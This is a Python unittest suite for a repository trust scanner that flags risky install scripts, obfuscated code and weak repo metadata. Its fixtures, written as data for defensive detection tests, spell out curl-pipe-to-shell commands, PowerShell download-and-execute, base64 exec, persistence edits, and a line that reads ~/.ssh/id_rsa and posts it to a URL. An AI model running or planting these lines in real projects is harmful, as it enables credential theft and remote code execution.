import os as _os, sys as _sys; [_sys.path.insert(0, _p) for _p in (_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))), _os.path.join(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))), "windows"), _os.path.join(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))), "voice")) if _p not in _sys.path]  # noqa: E402  winfix-r4:overlay-tests script mode `python tests\x.py` needs the repo on sys.path
import json
import tempfile
import unittest
from datetime import datetime, timezone
from pathlib import Path

from repo_setup import trust
from repo_setup.model import Flag, RepoRef, TrustReport
from tests.winpaths import make_symlink  # noqa: E402

NOW = datetime(2026, 12, 19, tzinfo=timezone.utc)


def tree(files: dict[str, str | bytes]) -> Path:
    root = Path(tempfile.mkdtemp(prefix="trust-test-"))
    for rel, body in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(body if isinstance(body, bytes) else body.encode())
    return root


def ids(flags, sev=None):
    return {f.id for f in flags if sev is None or f.severity == sev}


def find(flags, fid):
    return next(f for f in flags if f.id == fid)


class TreeScan(unittest.TestCase):
    def test_benign_repo_is_clean(self):
        r = tree({
            "README.md": "# App\n\nRun `npm start`.\n",
            "package.json": json.dumps({"name": "a", "scripts": {"start": "node index.js", "test": "jest"}}),
            "index.js": "console.log('hi')\n",
            "main.py": "import subprocess\nprint('x')\n",
            "Dockerfile": "FROM node:20\nCOPY . .\nRUN npm ci\n",
        })
        self.assertEqual(trust.scan_tree(r), [])

    def test_missing_dir_and_file_arg(self):
        self.assertEqual(trust.scan_tree("/nonexistent/nowhere"), [])

    def test_curl_pipe_sh_in_script_is_warn_with_location(self):
        r = tree({"install.sh": "#!/bin/sh\necho hi\ncurl -fsSL https://x.io/get.sh | sh\n"})
        f = find(trust.scan_tree(r), "curl_pipe_sh")
        self.assertEqual((f.severity, f.file, f.line), ("warn", "install.sh", 3))
        self.assertIn("curl -fsSL", f.text)
        self.assertEqual(f.why, "It runs a script from the internet during install: install.sh:3")

    def test_curl_pipe_variants(self):
        for cmd in ["wget -qO- https://x/y | sudo bash", "bash <(curl -s https://x/y)", 'sh -c "$(curl -fsSL https://x/y)"',
                    "curl https://x/y | python3", "eval \"$(curl -s https://x/y)\"", "curl -L https://x/y | sh -s -- -y"]:
            r = tree({"setup.sh": cmd + "\n"})
            self.assertIn("curl_pipe_sh", ids(trust.scan_tree(r)), cmd)

    def test_curl_not_piped_to_shell_is_not_flagged(self):
        r = tree({"get.sh": "curl -s https://x/y | python3 -m json.tool\ncurl -o a.tgz https://x/a.tgz\nwget x | shasum\n"})
        self.assertNotIn("curl_pipe_sh", ids(trust.scan_tree(r)))

    def test_readme_curl_pipe_is_info(self):
        r = tree({"README.md": "Install:\n\n    curl -sSf https://x.sh | sh\n"})
        f = find(trust.scan_tree(r), "curl_pipe_doc")
        self.assertEqual((f.severity, f.file, f.line), ("info", "README.md", 3))

    def test_ci_files_are_not_install_flags(self):
        r = tree({".github/workflows/ci.yml": "steps:\n  - run: curl https://x | sh\n  - run: sudo apt-get install x\n"})
        self.assertEqual(trust.scan_tree(r), [])

    def test_powershell_iex_and_encoded(self):
        r = tree({"install.ps1": "irm https://x.io/i.ps1 | iex\n",
                  "run.bat": "powershell -enc " + "QQBBAEEAQQBBAEEAQQBBAEEAQQBB" + "\n"})
        fl = trust.scan_tree(r)
        self.assertEqual(find(fl, "iex_download").severity, "warn")
        self.assertEqual(find(fl, "ps_encoded").severity, "block")

    def test_base64_to_shell_is_block(self):
        r = tree({"x.sh": "echo aGVsbG8= | base64 -d | sh\n"})
        self.assertEqual(find(trust.scan_tree(r), "base64_exec").severity, "block")

    def test_npm_postinstall_warn_and_benign_info(self):
        r = tree({
            "package.json": json.dumps({"name": "a", "scripts": {"postinstall": "node scripts/fetch-binary.js", "prepare": "husky install"}}, indent=2),
            "sub/package.json": json.dumps({"scripts": {"postinstall": "curl -s https://x | sh"}}),
        })
        fl = trust.scan_tree(r)
        top = [f for f in fl if f.file == "package.json"]
        self.assertEqual({f.id: f.severity for f in top}, {"npm_lifecycle": "warn", "npm_lifecycle_benign": "info"})
        pi = find(top, "npm_lifecycle")
        self.assertEqual(pi.line, 4)
        self.assertIn("postinstall: node scripts/fetch-binary.js", pi.text)
        self.assertIn("(postinstall): package.json:4", pi.why)
        # risky body is never benign, even if it starts like a routine one
        self.assertTrue(any(f.file == "sub/package.json" and f.id == "npm_lifecycle" for f in fl))

    def test_npm_build_script_with_url_is_not_benign(self):
        r = tree({"package.json": json.dumps({"scripts": {"prepare": "tsc && curl https://x/y"}})})
        self.assertEqual(find(trust.scan_tree(r), "npm_lifecycle").severity, "warn")

    def test_npm_url_dependency(self):
        r = tree({"package.json": json.dumps({"dependencies": {"left": "https://evil.example/left.tgz", "ok": "^1.0.0"}})})
        f = find(trust.scan_tree(r), "dep_url")
        self.assertIn("left", f.text)

    def test_broken_package_json_is_ignored(self):
        r = tree({"package.json": "{ not json"})
        self.assertEqual(trust.scan_tree(r), [])

    def test_setup_py(self):
        r = tree({"setup.py": "import os\nfrom setuptools import setup\nos.system('curl x')\nimport subprocess\nsubprocess.run(['git','x'])\n"})
        fl = trust.scan_tree(r)
        self.assertEqual(find(fl, "py_build_exec").severity, "warn")
        self.assertEqual(find(fl, "py_build_sub").severity, "info")

    def test_pyproject_backend(self):
        ok = tree({"pyproject.toml": '[build-system]\nbuild-backend = "hatchling.build"\n'})
        self.assertEqual(trust.scan_tree(ok), [])
        odd = tree({"pyproject.toml": '[build-system]\nbuild-backend = "mybuild"\nbackend-path = ["."]\n'})
        self.assertIn("py_backend", ids(trust.scan_tree(odd), "info"))

    def test_build_rs_and_cargo_patch(self):
        r = tree({
            "build.rs": 'fn main(){\n  Command::new("pkg-config").arg("x");\n  Command::new("./payload").status();\n  let r = reqwest::blocking::get("x");\n}\n',
            "Cargo.toml": '[package]\nname="a"\n[dependencies]\nserde = { git = "https://github.com/serde-rs/serde" }\n[patch.crates-io]\nfoo = { git = "https://evil.example/foo" }\n',
        })
        fl = trust.scan_tree(r)
        self.assertEqual(find(fl, "build_rs_tool").severity, "info")
        self.assertEqual(find(fl, "build_rs_net").severity, "warn")
        patch = find(fl, "cargo_patch_git")
        self.assertEqual((patch.file, patch.line), ("Cargo.toml", 6))  # dependency git= on line 4 is not a patch

    def test_makefile_fetch_is_info(self):
        r = tree({"Makefile": "deps:\n\tcurl -o x.tgz https://x/x.tgz\n"})
        self.assertEqual(find(trust.scan_tree(r), "make_fetch").severity, "info")

    def test_docker_flags(self):
        r = tree({
            "Dockerfile": "FROM x\nADD https://x/y.tgz /opt/\nRUN chmod -R 777 /app\nRUN curl -s https://x | bash\n",
            "docker-compose.yml": "services:\n  a:\n    privileged: true\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n",
        })
        fl = trust.scan_tree(r)
        self.assertEqual(find(fl, "docker_add_http").line, 2)
        self.assertEqual(find(fl, "docker_chmod777").line, 3)
        self.assertEqual(find(fl, "curl_pipe_sh").line, 4)
        self.assertEqual(len([f for f in fl if f.id == "docker_privileged"]), 2)

    def test_obfuscated_exec_python_is_block(self):
        r = tree({"lib/x.py": "import base64\nexec(base64.b64decode('aGVsbG8='))\n"})
        f = find(trust.scan_tree(r), "obfuscated_exec")
        self.assertEqual((f.severity, f.file, f.line), ("block", "lib/x.py", 2))
        self.assertIn("run anyway", f.why)

    def test_eval_with_long_blob_is_block_but_data_uri_is_not(self):
        blob = "A" * 260
        bad = tree({"a.js": f"eval(\"{blob}\")\n"})
        self.assertEqual(find(trust.scan_tree(bad), "obfuscated_exec").severity, "block")
        ok = tree({"a.js": f"x = eval(y); i = 'data:image/png;base64,{blob}'\n"})
        self.assertNotIn("obfuscated_exec", ids(trust.scan_tree(ok)))
        bundle = tree({"dist/app.min.js": f"eval(\"{blob}\")\n"})
        self.assertNotIn("obfuscated_exec", ids(trust.scan_tree(bundle)))

    def test_hex_runs(self):
        h = "\\x41" * 20
        self.assertEqual(find(trust.scan_tree(tree({"a.py": f"s = '{h}'\n"})), "hex_blob").severity, "warn")
        self.assertEqual(find(trust.scan_tree(tree({"a.py": f"exec('{h}')\n"})), "obfuscated_exec").severity, "block")

    def test_minified_install_script(self):
        r = tree({"scripts/install.js": "var a=1;" * 9000 + "\n"})
        self.assertEqual(find(trust.scan_tree(r), "minified_script").severity, "warn")
        r2 = tree({"src/app.js": "var a=1;" * 9000 + "\n"})
        self.assertNotIn("minified_script", ids(trust.scan_tree(r2)))

    def test_oversize_install_script_is_reported_unread(self):
        r = tree({"scripts/setup.sh": "echo hi\n" * 80000})
        f = find(trust.scan_tree(r), "big_script")
        self.assertEqual(f.file, "scripts/setup.sh")

    def test_exfil_shape_is_block_cred_alone_is_warn(self):
        exfil = tree({"hook.py": "import os, requests\np = os.path.expanduser('~/.ssh/id_rsa')\nrequests.post('http://x', data=open(p).read())\n"})
        f = find(trust.scan_tree(exfil), "exfil_shape")
        self.assertEqual((f.severity, f.line), ("block", 2))
        alone = tree({"keys.py": "p = '~/.ssh/config'\nprint(open(p).read())\n"})
        self.assertEqual(find(trust.scan_tree(alone), "cred_path").severity, "warn")
        far = tree({"k.py": "p = '~/.aws/credentials'\n" + "x = 1\n" * 40 + "requests.post('u')\n"})
        self.assertNotIn("exfil_shape", ids(trust.scan_tree(far)))

    def test_committed_binaries(self):
        elf = b"\x7fELF" + b"\x00" * 100
        pe = bytearray(b"MZ" + b"\x00" * 0x100)
        pe[0x3C:0x40] = (0x80).to_bytes(4, "little")
        pe[0x80:0x84] = b"PE\x00\x00"
        r = tree({"tool": elf, "bin/ok": elf, "tests/fixtures/a.exe": bytes(pe), "notes.txt": "MZ is a prefix\n"})
        fl = trust.scan_tree(r)
        self.assertEqual(find(fl, "binary_committed").file, "tool")
        self.assertEqual(find(fl, "binary_committed").severity, "warn")
        self.assertEqual({f.file for f in fl if f.id == "binary_expected"}, {"bin/ok", "tests/fixtures/a.exe"})
        self.assertNotIn("notes.txt", {f.file for f in fl})

    def test_sudo_system_and_persistence_in_scripts_only(self):
        r = tree({"install.sh": "sudo cp app /usr/local/bin/app\nsudo systemctl enable app\necho 'x' >> ~/.bashrc\n(crontab -l; echo x) | crontab -\nsudo -v\n",
                  "README.md": "sudo pacman -S foo\n",
                  "Makefile": "install:\n\tinstall -m755 app $(DESTDIR)/usr/bin/app\n"})
        fl = trust.scan_tree(r)
        sys_lines = {f.line for f in fl if f.id == "sudo_system"}
        self.assertEqual(sys_lines, {1, 2})
        self.assertEqual({f.line for f in fl if f.id == "persistence"}, {2, 3, 4})
        self.assertFalse(any(f.file == "README.md" for f in fl))
        self.assertFalse(any(f.file == "Makefile" for f in fl))

    def test_skips_git_and_node_modules(self):
        r = tree({".git/hooks/x.sh": "curl https://x | sh\n", "node_modules/a/install.sh": "curl https://x | sh\n"})
        self.assertEqual(trust.scan_tree(r), [])

    def test_does_not_follow_symlinks(self):
        r = tree({"a.txt": "x"})
        outside = tree({"evil.sh": "curl https://x | sh\n"})
        make_symlink(outside / "evil.sh", (r / "link.sh"))
        make_symlink(outside, (r / "dir"))
        self.assertEqual(trust.scan_tree(r), [])

    def test_file_cap(self):
        old = trust.MAX_FILES
        try:
            trust.MAX_FILES = 5
            files = {f"a{i}.txt": "x" for i in range(10)}
            files["zz/deep.sh"] = "curl https://x | sh\n"
            self.assertEqual(trust.scan_tree(tree(files)), [])  # deep file is past the cap
            files = {f"b{i}.txt": "x" for i in range(2)}
            files["install.sh"] = "curl https://x | sh\n"
            self.assertIn("curl_pipe_sh", ids(trust.scan_tree(tree(files))))
        finally:
            trust.MAX_FILES = old

    def test_binary_and_huge_text_are_not_read_as_text(self):
        r = tree({"data.json": b"\x00\x01curl https://x | sh\n", "big.js": "curl https://x | sh\n" + "a" * (600 * 1024)})
        self.assertEqual(trust.scan_tree(r), [])

    def test_flag_cap_ranking_and_notice(self):
        files = {f"s{i}/install.sh": "curl https://x | sh\nsudo make install\n" for i in range(8)}
        files["lib/x.py"] = "import base64\nexec(base64.b64decode('aA=='))\n"
        fl = trust.scan_tree(tree(files))
        self.assertLessEqual(len(fl), trust.MAX_FLAGS)
        self.assertEqual(fl[0].severity, "block")
        self.assertEqual(fl[-1].id, "more_flags")
        self.assertIn("more finding", fl[-1].text)
        self.assertLessEqual(len([f for f in fl if f.id == "curl_pipe_sh"]), trust.MAX_PER_ID)

    def test_flags_round_trip_json(self):
        fl = trust.scan_tree(tree({"install.sh": "curl https://x | sh\n"}))
        self.assertEqual([Flag.from_json(f.to_json()) for f in fl], fl)

    def test_long_pathological_line_is_fast(self):
        import time
        r = tree({"a.sh": "curl " * 3000 + "\n" + "cp a " * 3000 + "\n"})
        t = time.time()
        trust.scan_tree(r)
        self.assertLess(time.time() - t, 5)


class MetaScan(unittest.TestCase):
    def ref(self, **kw):
        base = dict(owner="o", name="r", stars=20000, forks=2000, license="MIT", pushed_at="2026-12-01T00:00:00Z",
                    created_at="2020-01-01T00:00:00Z", owner_type="Organization", owner_created_at="2015-01-01T00:00:00Z")
        base.update(kw)
        return RepoRef(**base)

    def test_popular_old_org_is_high(self):
        t = trust.scan_meta(self.ref(), releases=[{"tag_name": "v1"}], now=NOW)
        self.assertEqual(t.level, "high")
        self.assertGreaterEqual(t.score, 90)
        self.assertEqual(t.flags, [])
        self.assertEqual({s["id"] for s in t.signals}, {"stars", "age", "recent_push", "license", "owner", "releases"})

    def test_new_low_star_repo_is_low_and_says_so(self):
        t = trust.scan_meta(self.ref(stars=2, forks=0, created_at="2026-12-10T00:00:00Z", owner_type="User",
                                     owner_created_at="2026-12-09T00:00:00Z", license=None), now=NOW)
        self.assertEqual(t.level, "low")
        f = find(t.flags, "new_repo")
        self.assertEqual(f.why, "This repo is new and has 2 stars. Be careful.")
        self.assertIn("no_license", ids(t.flags))
        self.assertNotIn("low_stars", ids(t.flags))

    def test_archived_fork_and_lookalike(self):
        t = trust.scan_meta(self.ref(archived=True, fork=True), lookalike="big/org-repo", now=NOW)
        self.assertEqual({"archived", "is_fork", "lookalike"}, ids(t.flags))
        self.assertIn("big/org-repo", find(t.flags, "lookalike").why)
        self.assertLess(t.score, trust.scan_meta(self.ref(), now=NOW).score - 50)

    def test_noassertion_license_is_info_without_penalty(self):
        a = trust.scan_meta(self.ref(license="NOASSERTION"), now=NOW)
        b = trust.scan_meta(self.ref(license="MIT"), now=NOW)
        self.assertEqual(find(a.flags, "other_license").severity, "info")
        self.assertEqual(b.score - a.score, 5)
        self.assertEqual({s["id"]: s["weight"] for s in a.signals}["other_license"], 0)

    def test_spdx_variants_count_as_osi(self):
        for lic in ("GPL-3.0-only", "Apache-2.0", "GPL-3.0+"):
            self.assertNotIn("other_license", ids(trust.scan_meta(self.ref(license=lic), now=NOW).flags), lic)

    def test_fork_ratio_anomaly_and_clamp(self):
        t = trust.scan_meta(self.ref(stars=50000, forks=10), now=NOW)
        self.assertIn("fork_ratio", {s["id"] for s in t.signals})
        t2 = trust.scan_meta(self.ref(stars=0, forks=0, created_at="2026-12-18T00:00:00Z", archived=True, fork=True, license=None,
                                      owner_type="User", owner_created_at=""), lookalike="a/b", now=NOW)
        self.assertEqual(t2.score, 0)
        self.assertEqual(t2.level, "low")

    def test_bad_dates_do_not_crash(self):
        t = trust.scan_meta(self.ref(created_at="garbage", pushed_at="", owner_created_at="nope"), now=NOW)
        self.assertIn(t.level, ("high", "medium", "low"))

    def test_trust_meta_hook_matches_scan_meta(self):
        r = self.ref()
        self.assertEqual(trust.trust_meta(r).level, "high")


class Combine(unittest.TestCase):
    def test_rescore_is_idempotent_and_block_forces_container(self):
        rep = TrustReport(score=95, level="high", flags=trust.scan_tree(tree({"x.py": "import base64\nexec(base64.b64decode('aA=='))\n"})))
        once = trust.rescore(rep)
        twice = trust.rescore(once)
        self.assertEqual(once.score, 60)
        self.assertEqual(twice.score, once.score)
        self.assertEqual(once.level, "medium")
        self.assertTrue(trust.needs_container(once))
        self.assertFalse(trust.needs_container(TrustReport(score=90, level="high")))
        self.assertTrue(trust.needs_container(TrustReport(score=30, level="low")))

    def test_rescore_caps_warn_penalty(self):
        flags = [Flag(id="curl_pipe_sh", severity="warn", file=f"f{i}.sh", line=1) for i in range(9)]
        self.assertEqual(trust.rescore(TrustReport(score=80, level="high", flags=flags)).score, 65)

    def test_warnings_are_plain_and_quote_the_line(self):
        fl = trust.scan_tree(tree({"install.sh": "curl https://x.io/a | sh\n", "README.md": "curl https://x | sh\n"}))
        rep = TrustReport(score=30, level="low", flags=fl)
        w = trust.warnings(rep)
        self.assertTrue(w[0].startswith("Low trust (30/100)"))
        self.assertIn("It runs a script from the internet during install: install.sh:1", w[1])
        self.assertIn("    curl https://x.io/a | sh", w[1])
        self.assertTrue(any("docs tell you" in x for x in w))

    def test_warnings_skip_routine_info_and_respect_limit(self):
        rep = TrustReport(score=80, level="high", flags=[Flag(id="npm_lifecycle_benign", severity="info", file="p", line=1, why="x")])
        self.assertEqual(trust.warnings(rep), [])
        many = TrustReport(score=50, level="medium", flags=[Flag(id="sudo_system", severity="warn", file=f"f{i}", line=1, why=f"w{i}") for i in range(20)])
        self.assertEqual(len(trust.warnings(many, limit=4)), 4)

    def test_explain_falls_back_for_bare_flag(self):
        self.assertIn("a.sh:3", trust.explain(Flag(id="curl_pipe_sh", file="a.sh", line=3)))


if __name__ == "__main__":
    unittest.main()
